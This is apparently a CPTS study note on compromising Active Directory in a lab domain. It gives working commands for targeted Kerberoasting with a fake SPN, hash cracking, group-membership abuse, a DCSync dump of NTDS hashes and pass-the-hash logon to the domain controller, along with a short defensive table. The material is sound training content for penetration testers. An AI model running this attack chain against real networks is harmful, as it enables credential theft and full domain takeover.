---
tags:
  - cpts
  - penetration-testing
  - active-directory-compromise
date: "{{DATE}}"
status: complete
difficulty: advanced

---

# Active Directory Compromise

> **🎯 Objective:** Achieve Domain Administrator access through systematic privilege escalation and credential harvesting in an enterprise network.

---

## 📋 Overview

Active Directory (AD) compromise represents the final phase of enterprise network penetration testing. This involves leveraging GenericWrite privileges for targeted Kerberoasting, exploiting Server Admins group membership for DCSync attacks, and achieving Domain Administrator access through systematic privilege escalation and credential harvesting.

**Key Concepts:**
- Active Directory
- GenericWrite Privileges
- Kerberoasting
- DCSync Attacks

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV -O --script=banner,http-title <TARGET_IP>
```

### Service-Specific Enumeration
```bash
crackmapexec smb <TARGET_IP> -u 'mssqladm' -p 'DBAilfreight1!'
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Unrestricted File Upload → RCE | Full system compromise | Critical |
| Command Injection → System compromise | Complete control over the target | High |
| Insecure File Shares → Credential exposure | Credentials exposed to attackers | High |
| Weak Active Directory Passwords → Domain compromise | Compromise of domain credentials | High |
| Excessive AD Group Privileges → Lateral movement | Easy lateral movement within the network | Medium |
| GenericWrite ACL Misconfiguration → Privilege escalation | Elevation of privileges | Critical |
| DCSync Privileges → Complete domain access | Full control over Active Directory | Critical |

### Misconfiguration Checklist
- [ ] Unrestricted file upload vulnerabilities
- [ ] Command injection flaws in web applications
- [ ] Insecure file shares with sensitive data
- [ ] Weak Active Directory passwords
- [ ] Excessive privileges assigned to AD groups
- [ ] GenericWrite ACL misconfigurations

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Targeted Kerberoasting
```bash
# PSCredential object creation
$SecPassword = ConvertTo-SecureString 'DBAilfreight1!' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('INLANEFREIGHT\mssqladm', $SecPassword)

# Fake SPN assignment
Set-DomainObject -credential $Cred -Identity ttimmons -SET @{serviceprincipalname='acmetesting/LEGIT'} -Verbose

# Verification:
[*] Setting 'serviceprincipalname' to 'acmetesting/LEGIT' for object 'ttimmons'

# TGS ticket extraction
proxychains GetUserSPNs.py -dc-ip 172.16.8.3 INLANEFREIGHT.LOCAL/mssqladm -request-user ttimmons

# Password cracking
hashcat -m 13100 ttimmons_tgs /usr/share/wordlists/rockyou.txt
```

### Attack Vector 2: DCSync Privileges Inheritance
```bash
# PSCredential object for ttimmons
$timpass = ConvertTo-SecureString '[CRACKED_PASSWORD]' -AsPlainText -Force
$timcreds = New-Object System.Management.Automation.PSCredential('INLANEFREIGHT\ttimmons', $timpass)

# Server Admins group addition
$group = Convert-NameToSid "Server Admins"
Add-DomainGroupMember -Identity $group -Members 'ttimmons' -Credential $timcreds -verbose

# Verification:
[*] Adding member 'ttimmons' to group 'S-1-5-21-2814148634-3729814499-1637837074-1622'

# NTDS database extraction
proxychains secretsdump.py ttimmons@172.16.8.3 -just-dc-ntlm

# Pass-the-Hash authentication to DC
proxychains evil-winrm -i 172.16.8.3 -u Administrator -H [DOMAIN_ADMIN_HASH]
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Domain Administrator capabilities:
- Complete Active Directory control
- All user account access
- Group Policy modification rights
- Trust relationship management
- Certificate Authority access (if present)

# Evidence collection priorities:
- Screenshot of Domain Controller access
- NTDS database dump completion
- Administrative command execution proof
- Network topology confirmation

# Cleanup and Documentation
Set-DomainObject -credential $Cred -Identity ttimmons -Clear serviceprincipalname -Verbose
Remove-DomainGroupMember -Identity "Server Admins" -Members 'ttimmons' -Credential $timcreds -verbose
```

### Persistence & Lateral Movement
```bash
# Maintain persistence:
- Create scheduled tasks
- Modify registry keys for backdoor access

# Lateral movement:
- Use compromised credentials to pivot through the network
- Exploit other vulnerabilities for further access
```

---

## 🗺️ Exam Mental Model

```text
Active Directory Compromise -> GenericWrite Privileges -> Targeted Kerberoasting -> DCSync Attacks -> Domain Administrator Access
```

> [!SUCCESS] Active Directory Rule of Thumb
> Always verify and document each step in the attack chain to maintain operational security.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Unrestricted File Upload → RCE | Monitor for suspicious file uploads | Implement strict upload restrictions |
| Command Injection → System compromise | Use WAFs and IDS/IPS | Regularly patch and update applications |
| Insecure File Shares → Credential exposure | Enable encryption on shares | Restrict access to sensitive data |
| Weak Active Directory Passwords → Domain compromise | Enforce strong password policies | Implement multi-factor authentication |
| Excessive AD Group Privileges → Lateral movement | Audit group memberships regularly | Limit privileges to least necessary |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Identify and exploit GenericWrite privileges for targeted Kerberoasting.
> 2. Use BloodHound for attack path visualization and analysis.
> 3. Ensure proper cleanup and documentation after completing the compromise.

---

## 🔗 Related Topics

- [[Active Directory Enumeration]]
- [[Privilege Escalation Techniques]]
- [[DCSync Attacks]]

---

## 🧪 Practice

- [ ] HTB Room: Active Directory Compromise
- [ ] CTF Challenge: Kerberoasting Attack
- [ ] Reproduce exploit manually without tools